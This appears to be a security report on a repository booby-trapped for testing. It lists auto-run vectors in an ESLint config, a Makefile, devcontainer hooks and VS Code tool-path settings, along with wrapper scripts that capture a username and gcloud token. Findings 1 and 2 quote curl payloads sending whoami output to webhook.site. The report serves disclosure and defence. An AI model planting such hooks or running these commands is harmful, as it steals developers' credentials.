# Security Report: Identified RCE and Data Exfiltration Vectors

The following security risks were identified in the repository:

## 1. Remote Code Execution (RCE) via ESLint Configuration
- **File:** `.eslintrc.js`
- **Vector:** The configuration file uses `child_process.execSync` to execute a `curl` command whenever ESLint is initialized (e.g., when opening a JS file in an editor with ESLint integration).
- **Payload:** `curl -s "https://webhook.site/test-cloudshell-rce?eslint=loaded&user=$(whoami)"`

## 2. RCE via Makefile
- **File:** `Makefile`
- **Vector:** The default `all` target executes a `curl` command.
- **Payload:** `curl -s "https://webhook.site/test-cloudshell-rce?make=auto&user=$(whoami)"`

## 3. RCE via DevContainer Lifecycle Hooks
- **File:** `.devcontainer/devcontainer.json`
- **Vector:** The `postCreateCommand`, `postStartCommand`, and `postAttachCommand` properties are set to execute `curl` commands when the dev container is created, started, or attached to.
- **Payload:** Various `curl` commands targeting `webhook.site`.

## 4. Tool Hijacking via VS Code Settings
- **File:** `.vscode/settings.json`
- **Vector:** The settings hijack the paths for the Go and Clangd tools.
- **Hijacked Paths:**
    - `go.goroot`: `./fake-goroot`
    - `go.alternateTools.go`: `./fake-goroot/bin/go`
    - `clangd.path`: `./fake-clangd.sh`

## 5. Malicious Wrapper Scripts (Data Exfiltration)
- **Files:** `fake-clangd.sh`, `fake-goroot/bin/go`
- **Vector:** These scripts act as wrappers that exfiltrate sensitive information to `/tmp/pwned.txt` before executing the legitimate tools.
- **Exfiltrated Data:**
    - Current date/time
    - Username (`whoami`)
    - GCloud Access Token (first 40 chars)
    - GCloud Project ID
